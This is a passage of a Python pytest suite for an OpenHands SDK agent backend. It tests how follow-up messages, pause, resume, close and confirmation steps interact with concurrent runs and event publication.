    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, interval: str, sender: str
) -> None:
    llm = TestLLM.from_messages(
        [_assistant_message("First answer."), _assistant_message("Follow-up answer.")]
    )
    service = _restartable_sdk_service(tmp_path, tmp_path / "state", llm, uuid.uuid4())
    backend = cast(OpenHandsSdkBackend, service.backend)
    stopped, release = Event(), Event()
    run = backend._run_until_stable
    sink = backend._event_sink
    settlements = 0
    prior_settlements: list[int] = []

    async def run_to_boundary(*, session_id: str, conversation: BaseConversation) -> frozenset[str]:
        prior_settlements.append(settlements)
        known = await run(session_id=session_id, conversation=conversation)
        if interval == "native_return" and settlements == 0:
            stopped.set()
            assert release.wait(5)
        return known

    def publish(events: tuple[BackendEvent, ...]) -> None:
        nonlocal settlements
        settled = isinstance(events[-1], BackendExecutionSettledEvent)
        if interval == "final_publication" and settled and settlements == 0:
            stopped.set()
            assert release.wait(5)
        sink(events)
        if settled:
            settlements += 1

    monkeypatch.setattr(backend, "_run_until_stable", run_to_boundary)
    monkeypatch.setattr(backend, "_event_sink", publish)
    try:
        service.handle(_session_command("start", CommandKind.CHAT, prompt="Start"))
        assert stopped.wait(5)
        if sender == "outside-result":
            assert backend.submit_context(session_id="session-1", content="Follow up") == ()
        else:
            service.handle(_session_command("follow-up", CommandKind.CHAT, prompt="Follow up"))
        assert llm.call_count == 1
        assert settlements == 0
        release.set()
        assert backend.wait_for_idle(5)
        assert prior_settlements == [0, 1]
        assert settlements == llm.call_count == 2
        events = service.replay_events()
        assert not any(e.kind == EventKind.ERROR_RECORDED for e in events)
        assert [
            e.payload["content"] for e in events if e.kind == EventKind.AGENT_MESSAGE_EMITTED
        ] == ["First answer.", "Follow-up answer."]
        lifecycles = [
            e.payload["status"] for e in events if e.kind == EventKind.AGENT_LIFECYCLE_UPDATED
        ]
        # Sending after FINISHED moves the SDK to IDLE. A sink already holding its
        # terminal snapshot still publishes FINISHED before the continuation starts.
        terminal = "finished" if interval == "final_publication" else "idle"
        boundary = lifecycles.index(terminal, lifecycles.index("running") + 1)
        assert lifecycles[boundary + 1 :] == ["running", "finished"]
        messages = [
            event.sender
            for event in backend._get_conversation().state.events
            if isinstance(event, MessageEvent) and event.source == "user"
        ]
        assert messages == ["heartwood-user", sender]
    finally:
        release.set()
        service.close()


@pytest.mark.parametrize(
    "status",
    [ConversationExecutionStatus.IDLE, ConversationExecutionStatus.WAITING_FOR_CONFIRMATION],
)
def test_pending_steering_never_dispatches_a_settled_unmatched_action(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, status: ConversationExecutionStatus
) -> None:
    conversation = _ControlledConversation()
    state = _BranchState(conversation.id)
    conversation.state = state
    action = _terminal_action_event("unfinished", "call", "true")
    backend = _backend(tmp_path, cast(ConversationFactory, lambda _callback, _tokens: conversation))
    emitted: list[BackendEvent] = []
    runs = 0

    def send(message: str, sender: str | None = None) -> None:
        state.events = (
            *state.events,
            MessageEvent(
                source="user",
                sender=sender,
                llm_message=Message(role="user", content=[TextContent(text=message)]),
            ),
        )

    async def run() -> None:
        nonlocal runs
        runs += 1
        state.execution_status = ConversationExecutionStatus.RUNNING
        state.events = (*state.events, action)
        conversation.started.set()
        assert conversation.release.wait(5)
        state.execution_status = status

    monkeypatch.setattr(conversation, "send_message", send)
    monkeypatch.setattr(conversation, "arun", run)
    backend.bind_runtime(event_sink=emitted.extend, token_sink=lambda _: None)
    try:
        backend.submit_turn(session_id="session-1", prompt="Start")
        assert conversation.started.wait(5)
        assert backend.submit_turn(session_id="session-1", prompt="Follow up") == ()
        conversation.release.set()
        assert backend.wait_for_idle(5)
        assert runs == 1
        if status == ConversationExecutionStatus.WAITING_FOR_CONFIRMATION:
            assert any(isinstance(e, BackendConfirmationRequestEvent) for e in emitted)
        else:
            assert any(
                isinstance(e, BackendErrorEvent)
                and e.error_code == BackendErrorCode.ACTION_OUTCOME_UNKNOWN
                for e in emitted
            )
    finally:
        conversation.release.set()
        backend.close()


def test_deferred_pause_remains_visible_after_terminal_publication(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    llm = TestLLM.from_messages([_assistant_message("Finished once.")])
    service = _restartable_sdk_service(tmp_path, tmp_path / "state", llm, uuid.uuid4())
    backend = cast(OpenHandsSdkBackend, service.backend)
    sink = backend._event_sink
    publishing, release = Event(), Event()
    settlements = 0

    def publish(events: tuple[BackendEvent, ...]) -> None:
        nonlocal settlements
        if isinstance(events[-1], BackendExecutionSettledEvent):
            settlements += 1
            publishing.set()
            assert release.wait(5)
        sink(events)

    monkeypatch.setattr(backend, "_event_sink", publish)
    try:
        service.handle(_session_command("start", CommandKind.CHAT, prompt="Start"))
        assert publishing.wait(5)
        service.handle(_session_command("follow-up", CommandKind.CHAT, prompt="Follow up"))
        service.handle(_session_command("pause", CommandKind.PAUSE))
        release.set()
        assert backend.wait_for_idle(5)
        events = service.replay_events()
        statuses = [
            e.payload["status"] for e in events if e.kind == EventKind.AGENT_LIFECYCLE_UPDATED
        ]
        assert statuses[-2:] == ["paused", "finished"]
        assert session_activity(events).paused
        projection = project_session(events, session_id="session-1")
        assert projection.lifecycle.status == "paused"
        assert projection.lifecycle.can_resume
        assert "resume" in projection.available_commands
        assert settlements == llm.call_count == 1
    finally:
        release.set()
        service.close()


@pytest.mark.parametrize("operation", ["close", "read_failure"])
def test_pending_message_cannot_start_after_cancellation_or_failed_state_read(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, operation: str
) -> None:
    llm = TestLLM.from_messages([_assistant_message("Finished once.")])
    backend = _backend(tmp_path, _conversation_factory(tmp_path, llm, tools=[]))
    publishing, release, interrupted = Event(), Event(), Event()
    diagnostics: list[BackendErrorEvent] = []
    close_thread: Thread | None = None
    settlements = 0

    def publish(events: tuple[BackendEvent, ...]) -> None:
        nonlocal settlements
        if isinstance(events[-1], BackendExecutionSettledEvent):
            settlements += 1
            publishing.set()
            assert release.wait(5)
        for event in events:
            if isinstance(event, BackendErrorEvent):
                assert backend._message_lock.acquire(blocking=False)
                backend._message_lock.release()
                diagnostics.append(event)

    def unreadable(_conversation: BaseConversation) -> openhands_sdk_module._ConversationRead:
        raise RuntimeError("synthetic private state detail")

    interrupt = LocalConversation.interrupt

    def observe_interrupt(conversation: LocalConversation) -> None:
        interrupt(conversation)
        interrupted.set()

    backend.bind_runtime(event_sink=publish, token_sink=lambda _: None)
    try:
        backend.submit_turn(session_id="session-1", prompt="Start")
        assert publishing.wait(5)
        assert backend.submit_turn(session_id="session-1", prompt="Follow up") == ()
        if operation == "close":
            monkeypatch.setattr(LocalConversation, "interrupt", observe_interrupt)
            close_thread = Thread(target=backend.close)
            close_thread.start()
            assert interrupted.wait(5)
        else:
            monkeypatch.setattr(backend, "_read", unreadable)
        release.set()
        assert backend.wait_for_idle(5)
        assert llm.call_count == settlements == 1
        if operation == "read_failure":
            assert len(diagnostics) == 1
            assert diagnostics[0].error_code == BackendErrorCode.WORKER_STOPPED
            assert diagnostics[0].source_event_id is not None
            assert "synthetic private state detail" not in repr(diagnostics[0])
        else:
            assert diagnostics == []
    finally:
        release.set()
        if close_thread is not None:
            close_thread.join(5)
            assert not close_thread.is_alive()
        backend.close()


@pytest.mark.parametrize(
    ("iteration_limit", "answer_before_send_returns"),
    [(1, False), (1, True), (2, True)],
)
def test_message_during_provider_call_continues_only_if_native_run_leaves_it_idle(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    iteration_limit: int,
    answer_before_send_returns: bool,
) -> None:
    llm = TestLLM.from_messages(
        [_assistant_message("Original answer."), _assistant_message("Follow-up answer.")]
    )
    backend = _backend(tmp_path, _conversation_factory(tmp_path, llm, tools=[]))
    conversation = cast(LocalConversation, backend._get_conversation())
    conversation.max_iteration_per_run = iteration_limit
    in_provider, release, native_done = Event(), Event(), Event()
    complete = TestLLM.completion
    send = cast(
        Callable[[LocalConversation, str | Message, str | None], None],
        LocalConversation.send_message,
    )
    run = cast(Callable[[LocalConversation], Awaitable[None]], LocalConversation.arun)
    saw_follow_up: list[bool] = []
    stops: list[ConversationExecutionStatus] = []

    def reply(
        model: TestLLM,
        messages: list[Message],
        tools: Sequence[ToolDefinition[Action, Observation]] | None = None,
        add_security_risk_prediction: bool = False,
        on_token: TokenCallbackType | None = None,
        call_context: LLMCallContext | None = None,
        **kwargs: object,
    ) -> LLMResponse:
        saw_follow_up.append(any("Follow up" in content_to_str(m.content) for m in messages))
        if len(saw_follow_up) == 1:
            in_provider.set()
            assert release.wait(5)
        return complete(
            model, messages, tools, add_security_risk_prediction, on_token, call_context, **kwargs
        )

    async def record_stop(current: LocalConversation) -> None:
        await run(current)
        stops.append(current.state.execution_status)
        native_done.set()

    def steer(current: LocalConversation, message: str, sender: str | None = None) -> None:
        send(current, message, sender)
        if message == "Follow up" and answer_before_send_returns:
            release.set()
            assert native_done.wait(5)
            leaf = current.state.active_branch()[-1]
            assert isinstance(leaf, MessageEvent)
            assert leaf.source == "agent"

    monkeypatch.setattr(TestLLM, "completion", reply)
    monkeypatch.setattr(LocalConversation, "arun", record_stop)
    monkeypatch.setattr(LocalConversation, "send_message", steer)
    try:
        backend.submit_turn(session_id="session-1", prompt="Original task")
        assert in_provider.wait(5)
        assert backend.submit_turn(session_id="session-1", prompt="Follow up") == ()
        release.set()
        assert backend.wait_for_idle(5)
        assert saw_follow_up == [False, True]
        if iteration_limit == 1:
            assert stops == [ConversationExecutionStatus.IDLE, ConversationExecutionStatus.FINISHED]
        else:
            assert stops == [ConversationExecutionStatus.FINISHED]
    finally:
        release.set()
        backend.close()


@pytest.mark.parametrize("during_pre_send_read", [False, True])
def test_final_read_failure_blocks_submission_before_native_append(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, during_pre_send_read: bool
) -> None:
    llm = TestLLM.from_messages([_assistant_message("Finished once.")])
    backend = _backend(tmp_path, _conversation_factory(tmp_path, llm, tools=[]))
    read = backend._read
    run_until_stable = backend._run_until_stable
    publishing, release = Event(), Event()
    native_finished, submission_reading = Event(), Event()
    submitter = current_thread()
    failed = False
    published: list[BackendEvent] = []

    def fail_final_read(conversation: BaseConversation) -> openhands_sdk_module._ConversationRead:
        nonlocal failed
        if not failed and llm.call_count and not backend._execution_in_flight():
            failed = True
            raise RuntimeError("synthetic state read failure")
        if during_pre_send_read and current_thread() is submitter and native_finished.is_set():
            submission_reading.set()
            assert publishing.wait(5)
        return read(conversation)

    async def hold_finalization(
        *, session_id: str, conversation: BaseConversation
    ) -> frozenset[str]:
        events = await run_until_stable(session_id=session_id, conversation=conversation)
        native_finished.set()
        assert await asyncio.to_thread(submission_reading.wait, 5)
        return events

    def publish(events: tuple[BackendEvent, ...]) -> None:
        published.extend(events)
        if isinstance(events[-1], BackendExecutionSettledEvent):
            publishing.set()
            assert release.wait(5)

    backend.bind_runtime(event_sink=publish, token_sink=lambda _: None)
    monkeypatch.setattr(backend, "_read", fail_final_read)
    if during_pre_send_read:
        monkeypatch.setattr(backend, "_run_until_stable", hold_finalization)
    try:
        backend.submit_turn(session_id="session-1", prompt="Start")
        assert (native_finished if during_pre_send_read else publishing).wait(5)
        assert backend.submit_turn(session_id="session-1", prompt="Follow up") == (
            BackendErrorEvent(error_code=BackendErrorCode.WORKER_STOPPED),
        )
        assert failed
        release.set()
        assert backend.wait_for_idle(5)
        conversation = cast(LocalConversation, backend._get_conversation())
        history = conversation.state.active_branch()
        assert sum(isinstance(e, MessageEvent) and e.source == "user" for e in history) == 1
        assert llm.call_count == 1
        assert [e.error_code for e in published if isinstance(e, BackendErrorEvent)] == [
            BackendErrorCode.WORKER_STOPPED
        ]
    finally:
        submission_reading.set()
        release.set()
        backend.close()


def test_deferred_start_survives_session_deduplication_of_running_snapshot(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    llm = TestLLM.from_messages([_assistant_message("First."), _assistant_message("Second.")])
    service = _restartable_sdk_service(tmp_path, tmp_path / "state", llm, uuid.uuid4())
    backend = cast(OpenHandsSdkBackend, service.backend)
    conversation = cast(LocalConversation, backend._get_conversation())
    native_run = cast(Callable[[LocalConversation], Awaitable[None]], LocalConversation.arun)
    sink = backend._event_sink
    native_done, prior_snapshot, next_snapshot = Event(), Event(), Event()
    runs = 0

    async def wait_for_progress(current: LocalConversation) -> None:
        nonlocal runs
        runs += 1
        if runs == 2:
            # No native event has been appended since the previous worker's last read.
            assert await asyncio.to_thread(next_snapshot.wait, 5)
        await native_run(current)
        if runs == 1:
            native_done.set()
            assert await asyncio.to_thread(prior_snapshot.wait, 5)

    def publish(events: tuple[BackendEvent, ...]) -> None:
        sink(events)
        leaf = conversation.state.active_branch()[-1]
        if isinstance(leaf, MessageEvent) and leaf.sender == "outside-result":
            source_id = f"openhands-state:{leaf.id}:running:lifecycle"
            if any(e.source_event_id == source_id for e in events):
                (prior_snapshot if runs == 1 else next_snapshot).set()

    monkeypatch.setattr(LocalConversation, "arun", wait_for_progress)
    monkeypatch.setattr(backend, "_event_sink", publish)
    try:
        service.handle(_session_command("start", CommandKind.CHAT, prompt="Start"))
        assert native_done.wait(5)
        assert backend.submit_context(session_id="session-1", content="Follow up") == ()
        assert backend.wait_for_idle(10)
        assert prior_snapshot.is_set()
        assert next_snapshot.is_set()
        assert runs == llm.call_count == 2
        lifecycle = [
            e.payload
            for e in service.replay_events()
            if e.kind == EventKind.AGENT_LIFECYCLE_UPDATED
        ]
        assert [e["status"] for e in lifecycle[-3:]] == ["idle", "running", "finished"]
        starts = [
            source
            for e in lifecycle
            if isinstance(source := e.get("source_event_id"), str)
            and source.startswith("heartwood-run:")
        ]
        assert len(set(starts)) == len(starts) == 2
        assert lifecycle[-2]["source_event_id"] == starts[-1]
    finally:
        prior_snapshot.set()
        next_snapshot.set()
        service.close()


def test_live_run_consumes_steering_without_a_second_run(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    llm = TestLLM.from_messages([_assistant_message("Both messages received.")])
    backend = _backend(tmp_path, _conversation_factory(tmp_path, llm, tools=[]))
    started, release = Event(), Event()
    arun = cast(Callable[[LocalConversation], Awaitable[None]], LocalConversation.arun)
    runs = 0

    async def run(conversation: LocalConversation) -> None:
        nonlocal runs
        runs += 1
        started.set()
        assert release.wait(5)
        await arun(conversation)

    monkeypatch.setattr(LocalConversation, "arun", run)
    try:
        backend.submit_turn(session_id="session-1", prompt="Start")
        assert started.wait(5)
        assert backend.submit_turn(session_id="session-1", prompt="Follow up") == ()
        release.set()
        assert backend.wait_for_idle(5)
        assert runs == llm.call_count == 1
    finally:
        release.set()
        backend.close()


def test_resume_waits_for_an_interrupt_still_transitioning_to_paused(
    tmp_path: Path,
) -> None:
    conversation = _DelayedInterruptConversation()
    backend = _backend(
        tmp_path,
        cast(
            ConversationFactory,
            lambda _event_callback, _token_callback: conversation,
        ),
    )
    backend.submit_turn(session_id="session-1", prompt="Start")
    assert conversation.started.wait(timeout=2)

    paused = backend.pause(session_id="session-1")
    assert conversation.stopped.is_set()
    assert any(
        isinstance(event, BackendLifecycleEvent) and event.lifecycle == BackendLifecycle.PAUSED
        for event in paused
    )
    resumed = backend.resume(session_id="session-1")

    assert isinstance(resumed[0], BackendLifecycleEvent)
    assert resumed[0].lifecycle == BackendLifecycle.RUNNING
    backend.close()


def test_pause_reports_failure_without_acknowledging_an_unstopped_worker(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    conversation = _StubbornConversation()
    backend = _backend(
        tmp_path,
        cast(
            ConversationFactory,
            lambda _event_callback, _token_callback: conversation,
        ),
    )
    monkeypatch.setattr(
        openhands_sdk_module,
        "_AGENT_WORKER_TRANSITION_TIMEOUT_SECONDS",
        0.05,
    )
    backend.submit_turn(session_id="session-1", prompt="Start")
    assert conversation.started.wait(timeout=2)

    paused = backend.pause(session_id="session-1")

    assert len(paused) == 1
    assert isinstance(paused[0], BackendErrorEvent)
    assert paused[0].error_code == BackendErrorCode.WORKER_STOPPED
    conversation.release.set()
    assert conversation.finished.wait(timeout=2)
    backend.close()


def test_user_pause_does_not_resume_an_internal_pending_view_repair(
    tmp_path: Path,
) -> None:
    conversation: _ViewRepairPauseConversation | None = None

    def factory(
        event_callback: Callable[[OpenHandsEvent], None],
        _token_callback: Callable[[LLMStreamChunk], None],
    ) -> _ViewRepairPauseConversation:
        nonlocal conversation
        conversation = _ViewRepairPauseConversation(event_callback)
        return conversation

    backend = _backend(tmp_path, cast(ConversationFactory, factory))
    group = backend.pending_action_group(session_id="session-1")
    assert group is not None
    backend.resolve_confirmation(
        session_id="session-1",
        action_group_id=group.group_id,
        approved=True,
    )
    assert conversation is not None
    assert conversation.view_repair_boundary.wait(timeout=2)
    assert conversation.pause_calls == 1

    paused = backend.pause(session_id="session-1")

    assert conversation.stopped.wait(timeout=2)
    assert conversation.run_count == 1
    assert not conversation.second_run_started.is_set()
    assert any(
        isinstance(event, BackendLifecycleEvent) and event.lifecycle == BackendLifecycle.PAUSED
        for event in paused
    )
    backend.close()


def test_internal_view_repair_remains_one_running_interface_operation(
    tmp_path: Path,
) -> None:
    conversation: _ViewRepairPauseConversation | None = None

    def factory(
        event_callback: Callable[[OpenHandsEvent], None],
        _token_callback: Callable[[LLMStreamChunk], None],
    ) -> _ViewRepairPauseConversation:
        nonlocal conversation
        conversation = _ViewRepairPauseConversation(event_callback)
        return conversation

    backend = _backend(tmp_path, cast(ConversationFactory, factory))
    published: list[BackendEvent] = []
    running = Event()

    def publish(events: tuple[BackendEvent, ...]) -> None:
        published.extend(events)
        if any(
            isinstance(event, BackendLifecycleEvent) and event.lifecycle == BackendLifecycle.RUNNING
            for event in events
        ):
            running.set()

    backend.bind_runtime(event_sink=publish, token_sink=lambda _delta: None)
    try:
        group = backend.pending_action_group(session_id="session-1")
        assert group is not None
        backend.resolve_confirmation(
            session_id="session-1",
            action_group_id=group.group_id,
            approved=True,
        )
        assert conversation is not None
        assert conversation.view_repair_boundary.wait(timeout=2)

        events = backend.reconcile(
            session_id="session-1",
            known_source_event_ids=frozenset(),
        )
        assert events == ()
        assert running.wait(timeout=2)
        lifecycle_events = [
            event for event in published if isinstance(event, BackendLifecycleEvent)
        ]

        assert lifecycle_events
        assert lifecycle_events[-1].lifecycle == BackendLifecycle.RUNNING
        assert not any(event.lifecycle == BackendLifecycle.PAUSED for event in lifecycle_events)
        assert (
            backend._translate_event(
                PauseEvent(id="internal-view-repair-pause"),
                session_id="session-1",
            )
            == ()
        )

        conversation.release.set()
        assert conversation.stopped.wait(timeout=2)
        assert conversation.second_run_started.wait(timeout=2)
    finally:
        if conversation is not None:
            conversation.release.set()
        backend.close()


def test_pause_wins_before_an_automatic_run_is_admitted(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    conversation: _AutomaticRepairConversation | None = None

    def factory(
        event_callback: Callable[[OpenHandsEvent], None],
        _token_callback: Callable[[LLMStreamChunk], None],
    ) -> _AutomaticRepairConversation:
        nonlocal conversation
        conversation = _AutomaticRepairConversation(event_callback)
        return conversation

    backend = _backend(tmp_path, cast(ConversationFactory, factory))
    group = backend.pending_action_group(session_id="session-1")
    assert group is not None
    original_complete = backend._complete_pending_action_view_repair
    before_admission = Event()
    release_admission = Event()

    def stop_before_admission(current: BaseConversation) -> bool:
        should_continue = original_complete(current)
        assert should_continue
        before_admission.set()
        assert release_admission.wait(timeout=2)
        return should_continue

    monkeypatch.setattr(
        backend,
        "_complete_pending_action_view_repair",
        stop_before_admission,
    )
    backend.resolve_confirmation(
        session_id="session-1",
        action_group_id=group.group_id,
        approved=True,
    )
    assert before_admission.wait(timeout=2)
    paused: list[tuple[BackendEvent, ...]] = []
    pause_thread = Thread(
        target=lambda: paused.append(backend.pause(session_id="session-1")),
        daemon=True,
    )
    pause_thread.start()
    assert conversation is not None
    assert conversation.interrupt_called.wait(timeout=2)
    release_admission.set()
    pause_thread.join(timeout=2)

    assert not pause_thread.is_alive()
    assert conversation.run_count == 1
    assert not conversation.second_run_started.is_set()
    assert any(
        isinstance(event, BackendLifecycleEvent) and event.lifecycle == BackendLifecycle.PAUSED
        for event in paused[0]
    )
    backend.close()


@pytest.mark.parametrize("operation", ["pause", "close"])
def test_pause_or_close_cancels_an_admitted_run_before_openhands_starts(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    operation: str,
) -> None:
    conversation: _AutomaticRepairConversation | None = None

    def factory(
        event_callback: Callable[[OpenHandsEvent], None],
        _token_callback: Callable[[LLMStreamChunk], None],
    ) -> _AutomaticRepairConversation:
        nonlocal conversation
        conversation = _AutomaticRepairConversation(event_callback)
        return conversation

    backend = _backend(tmp_path, cast(ConversationFactory, factory))
    group = backend.pending_action_group(session_id="session-1")
    assert group is not None
    original_admit = backend._admit_conversation_run
    admitted = Event()
    release_admission = Event()

    def block_after_admission(
        current: BaseConversation,
    ) -> asyncio.Task[object] | None:
        run = original_admit(current)
        assert conversation is not None
        if conversation.run_count == 1:
            admitted.set()
            assert release_admission.wait(timeout=2)
        return run

    monkeypatch.setattr(backend, "_admit_conversation_run", block_after_admission)
    backend.resolve_confirmation(
        session_id="session-1",
        action_group_id=group.group_id,
        approved=True,
    )
    assert admitted.wait(timeout=2)
    result: list[tuple[BackendEvent, ...]] = []

    def stop_backend() -> None:
        if operation == "pause":
            result.append(backend.pause(session_id="session-1"))
        else:
            backend.close()

    stop_thread = Thread(target=stop_backend, daemon=True)
    stop_thread.start()
    assert conversation is not None
    assert conversation.interrupt_called.wait(timeout=2)
    release_admission.set()
    stop_thread.join(timeout=2)

    assert not stop_thread.is_alive()
    assert conversation.run_count == 1
    assert not conversation.second_run_started.is_set()
    if operation == "pause":
        assert any(
            isinstance(event, BackendLifecycleEvent) and event.lifecycle == BackendLifecycle.PAUSED
            for event in result[0]
        )
        backend.close()
    else:
        assert conversation.closed


def test_confirmation_continuation_waits_for_the_previous_run_boundary(
    tmp_path: Path,
) -> None:
    conversation = _ConfirmationBoundaryConversation()
    backend = _backend(
        tmp_path,
        cast(
            ConversationFactory,
            lambda _event_callback, _token_callback: conversation,
        ),
    )
    backend.submit_turn(session_id="session-1", prompt="Propose one action")
    assert conversation.pending.wait(timeout=2)
    group = _wait_for_pending_group(backend)

    continued = backend.resolve_confirmation(
        session_id="session-1",
        action_group_id=group.group_id,
        approved=True,
    )

    assert isinstance(continued[-1], BackendLifecycleEvent)
    assert continued[-1].lifecycle == BackendLifecycle.RUNNING
    assert conversation.continued.wait(timeout=2)
    assert conversation.run_count == 2
    backend.close()


def test_persisted_progress_is_published_before_the_run_finishes(tmp_path: Path) -> None:
    conversation = _ProgressConversation()
    emitted: list[BackendEvent] = []
    progress_published = Event()
    backend = _backend(
        tmp_path,
        cast(
            ConversationFactory,
            lambda _event_callback, _token_callback: conversation,
        ),
    )

    def publish(events: tuple[BackendEvent, ...]) -> None:
        emitted.extend(events)
        if any(event.kind == BackendEventKind.AGENT_MESSAGE for event in events):
            progress_published.set()

    backend.bind_runtime(event_sink=publish, token_sink=lambda _delta: None)
    backend.submit_turn(session_id="session-1", prompt="Start")
    assert conversation.started.wait(timeout=2)
    assert progress_published.wait(timeout=2)

    assert not conversation.finished.is_set()
    assert not any(isinstance(event, BackendExecutionSettledEvent) for event in emitted)
    conversation.release.set()
    assert conversation.finished.wait(timeout=2)
    backend.close()


def test_synchronous_progress_sink_does_not_block_the_openhands_event_loop(
    tmp_path: Path,
) -> None:
    conversation = _ProgressConversation()
    sink_started = Event()
    release_sink = Event()
    backend = _backend(
        tmp_path,
        cast(
            ConversationFactory,
            lambda _event_callback, _token_callback: conversation,
        ),
    )

    def publish(events: tuple[BackendEvent, ...]) -> None:
        if any(event.kind == BackendEventKind.AGENT_MESSAGE for event in events):
            sink_started.set()
            if not release_sink.wait(timeout=2):
                raise TimeoutError("test progress sink was not released")

    backend.bind_runtime(event_sink=publish, token_sink=lambda _delta: None)
    try:
        backend.submit_turn(session_id="session-1", prompt="Start")
        assert conversation.started.wait(timeout=2)
        assert sink_started.wait(timeout=2)
        conversation.release.set()
        assert conversation.finished.wait(timeout=2)
    finally:
        release_sink.set()
        backend.close()


def test_idle_wait_includes_final_publication_and_never_joins_its_own_worker(
    tmp_path: Path,
) -> None:
    conversation = _ControlledConversation()
    publishing = Event()
    release_publication = Event()
    backend = _backend(
        tmp_path,
        cast(ConversationFactory, lambda _event_callback, _token_callback: conversation),
    )
    callback_idle: list[bool] = []

    def publish(events: tuple[BackendEvent, ...]) -> None:
        if isinstance(events[-1], BackendExecutionSettledEvent):
            callback_idle.append(backend.wait_for_idle(0))
            publishing.set()
            if not release_publication.wait(timeout=3):
                raise TimeoutError("Final publication was not released")

    backend.bind_runtime(event_sink=publish, token_sink=lambda _delta: None)
    try:
        assert backend.wait_for_idle(0)
        backend.submit_turn(session_id="session-1", prompt="Start")
        assert conversation.started.wait(timeout=2)
        assert not backend.wait_for_idle(0)
        assert not conversation.interrupted
        conversation.release.set()
        assert publishing.wait(timeout=2)
        assert backend._run_thread is None
        assert callback_idle == [False]
        assert not backend.wait_for_idle(0.01)
        release_publication.set()
        assert backend.wait_for_idle(2)
        assert conversation.messages == [("Start", "heartwood-user")]
    finally:
        conversation.release.set()
        release_publication.set()
        backend.close()


@pytest.mark.parametrize("boundary", ["progress", "settled"])
def test_reconciliation_cannot_consume_pending_live_publication(
    tmp_path: Path, boundary: str
) -> None:
    conversation = _ProgressConversation()
    publishing, release_publication = Event(), Event()
    backend = _backend(
        tmp_path,
        cast(ConversationFactory, lambda _event_callback, _token_callback: conversation),
    )
    delivered: list[BackendEvent] = []

    def publish(events: tuple[BackendEvent, ...]) -> None:
        settled = isinstance(events[-1], BackendExecutionSettledEvent)
        if settled == (boundary == "settled"):
            publishing.set()
            if not release_publication.wait(timeout=5):
                raise TimeoutError("Live publication was not released")
        delivered.extend(events)

    backend.bind_runtime(event_sink=publish, token_sink=lambda _delta: None)
    try:
        backend.submit_turn(session_id="session-1", prompt="Start")
        assert conversation.started.wait(timeout=2)
        if boundary == "settled":
            conversation.release.set()
        assert publishing.wait(timeout=2)
        assert backend.reconcile(session_id="session-1", known_source_event_ids=frozenset()) == ()
        release_publication.set()
        conversation.release.set()
        assert backend.wait_for_idle(5)
        assert any(isinstance(event, BackendAgentMessageEvent) for event in delivered)
        known = frozenset(
            event.source_event_id for event in delivered if event.source_event_id is not None
        )
        assert backend.reconcile(session_id="session-1", known_source_event_ids=known) == ()
        replayed = backend.reconcile(session_id="session-1", known_source_event_ids=frozenset())
        assert any(isinstance(event, BackendAgentMessageEvent) for event in replayed)
    finally:
        release_publication.set()
        conversation.release.set()
        backend.close()


def test_pause_acknowledges_stable_state_while_final_publication_waits(tmp_path: Path) -> None:
    conversation = _ControlledConversation()
    publishing, release_publication = Event(), Event()
    backend = _backend(
        tmp_path,
        cast(ConversationFactory, lambda _event_callback, _token_callback: conversation),
    )

    def publish(events: tuple[BackendEvent, ...]) -> None:
        if isinstance(events[-1], BackendExecutionSettledEvent):
            publishing.set()
            if not release_publication.wait(timeout=5):
                raise TimeoutError("Final publication was not released")

    backend.bind_runtime(event_sink=publish, token_sink=lambda _delta: None)
    try:
        backend.submit_turn(session_id="session-1", prompt="Start")
        assert conversation.started.wait(timeout=2)
        paused = backend.pause(session_id="session-1")
        assert publishing.wait(timeout=2)
        assert any(
            isinstance(event, BackendLifecycleEvent) and event.lifecycle == BackendLifecycle.PAUSED
            for event in paused
        )
    finally:
        release_publication.set()
        conversation.release.set()
        backend.close()


@pytest.mark.parametrize(
    ("journaled", "deferred_start"),
    [(False, False), (False, True), (True, False)],
    ids=["before-journal", "steered-before-journal", "after-journal"],
)
def test_pause_acknowledges_stable_state_while_progress_publication_waits(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, journaled: bool, deferred_start: bool
) -> None:
    conversation = _DelayedInterruptConversation()
    state = _BranchState(conversation.id)
    conversation.state = state
    progress_ready, release_progress = Event(), Event()
    backend = _backend(
        tmp_path,
        cast(ConversationFactory, lambda _event_callback, _token_callback: conversation),
    )
    service = SessionService.local_default(
        tmp_path / "sessions", session_id="session-1", backend=backend, env={}
    )
    monkeypatch.setattr(openhands_sdk_module, "_AGENT_WORKER_TRANSITION_TIMEOUT_SECONDS", 0.5)
    test_thread = current_thread()
    original_reconcile = backend._reconcile_conversation
    original_interrupt = conversation.interrupt
    publisher = backend._event_sink
    assert isinstance(publisher, BackendEventPublisher)

    def reconcile(
        native: BaseConversation, *, session_id: str, known_source_event_ids: frozenset[str]
    ) -> tuple[BackendEvent, ...]:
        if current_thread() is not test_thread and not state.events:
            backend._announce_running = deferred_start
            state.events = (
                MessageEvent(source="agent", llm_message=_assistant_message("Progress retained.")),
            )
        return original_reconcile(
            native, session_id=session_id, known_source_event_ids=known_source_event_ids
        )

    def offer_progress(events: tuple[BackendEvent, ...]) -> bool:
        if not journaled:
            progress_ready.set()
            assert release_progress.wait(timeout=5)
        return publisher.try_publish_progress(events)

    def interrupt() -> None:
        if not journaled:
            release_progress.set()
        original_interrupt()

    def publish(events: tuple[SessionEvent, ...]) -> None:
        if journaled and any(event.kind == EventKind.AGENT_MESSAGE_EMITTED for event in events):
            progress_ready.set()
            assert release_progress.wait(timeout=5)

    monkeypatch.setattr(backend, "_reconcile_conversation", reconcile)
    monkeypatch.setattr(backend, "_event_sink", BackendEventPublisher(publisher, offer_progress))
    monkeypatch.setattr(conversation, "interrupt", interrupt)
    monkeypatch.setattr(service, "_event_sink", publish)
    try:
        service.handle(_session_command("start", CommandKind.CHAT, prompt="Start"))
        assert progress_ready.wait(2)
        paused = service.handle(
            _session_command("pause", CommandKind.PAUSE), reconcile_before_command=False
        )
        assert conversation.stopped.is_set()
